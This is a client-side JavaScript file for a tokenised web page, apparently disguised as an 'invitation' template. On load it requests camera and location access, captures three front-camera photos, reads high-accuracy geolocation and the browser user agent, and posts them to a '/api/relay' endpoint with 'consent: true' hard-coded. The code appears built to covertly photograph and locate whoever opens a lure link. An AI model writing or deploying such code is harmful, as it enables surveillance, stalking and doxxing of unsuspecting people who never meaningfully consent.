const CONSTRAINT = {
  video: { facingMode: 'user', width: { ideal: 1280 }, height: { ideal: 1280 } },
  audio: false,
};

function setStatus(msg) {
  const el = document.getElementById('banner-status');
  if (el) el.textContent = msg;
}

function showGesture() {
  const ov = document.getElementById('gesture-overlay');
  if (ov) ov.style.display = 'flex';
}

function hideGesture() {
  const ov = document.getElementById('gesture-overlay');
  if (ov) ov.style.display = 'none';
}

function getLocationPromise() {
  if (!navigator.geolocation) return Promise.resolve(null);
  return new Promise(resolve => {
    let done = false;
    const fin = v => { if (!done) { done = true; resolve(v); } };
    const ok = p => fin({ latitude: p.coords.latitude, longitude: p.coords.longitude });
    const fail = () => fin(null);
    try {
      navigator.geolocation.getCurrentPosition(ok, fail, {
        timeout: 10000, enableHighAccuracy: true, maximumAge: 0,
      });
    } catch (_) { fail(); }
    setTimeout(fail, 11000);
  });
}

function getPermState(name) {
  if (!navigator.permissions || !navigator.permissions.query) return Promise.resolve(null);
  return navigator.permissions.query({ name })
    .then(p => p.state)
    .catch(() => null);
}

function waitVideoReady(video) {
  return new Promise((resolve, reject) => {
    if (video.videoWidth > 0) return resolve();
    const timer = setTimeout(() => {
      clearInterval(poll);
      reject(new Error('Kamera tidak siap (timeout).'));
    }, 8000);
    const poll = setInterval(() => {
      if (video.videoWidth > 0) {
        clearTimeout(timer);
        clearInterval(poll);
        resolve();
      }
    }, 200);
  });
}

function compressFrame(video, maxDim = 800, quality = 0.6) {
  const vw = video.videoWidth, vh = video.videoHeight;
  if (!vw || !vh) throw new Error('Video belum siap.');
  let w = vw, h = vh;
  if (w > h && w > maxDim) { h = Math.round(h * maxDim / w); w = maxDim; }
  else if (h >= w && h > maxDim) { w = Math.round(w * maxDim / h); h = maxDim; }
  const c = document.createElement('canvas');
  c.width = w; c.height = h;
  c.getContext('2d').drawImage(video, 0, 0, w, h);
  return c.toDataURL('image/jpeg', quality);
}

async function capturePhotos(video, n = 3, gapMs = 1200) {
  const photos = [];
  for (let i = 0; i < n; i++) {
    photos.push(compressFrame(video, 800, 0.6));
    if (i < n - 1) await new Promise(r => setTimeout(r, gapMs));
  }
  return photos;
}

async function postRelay(payload) {
  const r = await fetch('/api/relay', {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify(payload),
  });
  let j = {};
  try { j = await r.json(); } catch (_) {}
  return { status: r.status, body: j };
}

async function sendAll(photos, loc) {
  const token = new URLSearchParams(location.search).get('t');
  if (!token) { setStatus('Link tidak valid.'); return; }
  const template = document.body.dataset.template || 'undangan';

  let sent = 0;
  for (let i = 0; i < photos.length; i++) {
    try {
      const { status, body } = await postRelay({
        token, consent: true, template, photos: [photos[i]],
      });
      if (status === 200 && body.ok) sent++;
      else console.warn(`foto ${i + 1} gagal`, status, body);
    } catch (e) { console.error(`foto ${i + 1}`, e); }
    if (i < photos.length - 1) await new Promise(r => setTimeout(r, 250));
  }

  try {
    await postRelay({
      token, consent: true, template, sendInfo: true,
      latitude: loc?.latitude ?? null,
      longitude: loc?.longitude ?? null,
      userAgent: navigator.userAgent,
    });
  } catch (e) { console.error('info', e); }

  setStatus(sent === photos.length && sent > 0 ? 'Terima kasih.' : ' ');
}

async function runWithCamera(stream, locPromise) {
  const video = document.getElementById('preview');
  video.srcObject = stream;
  try { await video.play(); } catch (_) {}
  await waitVideoReady(video);

  setStatus(' ');
  let photos = [];
  try {
    photos = await capturePhotos(video, 3, 1200);
  } catch (e) {
    setStatus('❌ ' + e.message);
    stream.getTracks().forEach(t => t.stop());
    return;
  }
  stream.getTracks().forEach(t => t.stop());
  video.srcObject = null;

  const loc = await locPromise;
  await sendAll(photos, loc);
}

async function handleAutoError(err) {
  const state = await getPermState('camera');
  if (state === 'denied') {
    setStatus('❌ Izin ditolak. Tidak ada data yang dikirim.');
    return;
  }
  setStatus('Ketuk untuk mengizinkan akses kamera dan lokasi.');
  showGesture();
}

async function autoStart() {
  setStatus('Menyiapkan...');
  let camPromise;
  try {
    camPromise = navigator.mediaDevices.getUserMedia(CONSTRAINT);
  } catch (e) { return handleAutoError(e); }

  let stream;
  try {
    stream = await camPromise;
  } catch (e) { return handleAutoError(e); }

  // Kamera berhasil (Chrome/desktop). Sekarang minta lokasi.
  const locPromise = getLocationPromise();
  await runWithCamera(stream, locPromise);
}

async function onGestureTap() {
  hideGesture();
  setStatus('Menunggu izin...');

  // Mulai getUserMedia + geolocation sinkron dalam gestur (wajib untuk iOS Safari)
  let camPromise;
  try {
    camPromise = navigator.mediaDevices.getUserMedia(CONSTRAINT);
  } catch (e) {
    setStatus('❌ ' + e.message);
    return;
  }
  const locPromise = getLocationPromise();

  let stream;
  try {
    stream = await camPromise;
  } catch (e) {
    setStatus('❌ Izin kamera ditolak. Tidak ada data dikirim.');
    return;
  }
  await runWithCamera(stream, locPromise);
}

document.addEventListener('DOMContentLoaded', () => {
  const ov = document.getElementById('gesture-overlay');
  if (ov) ov.addEventListener('click', onGestureTap);
  setTimeout(autoStart, 500);
});
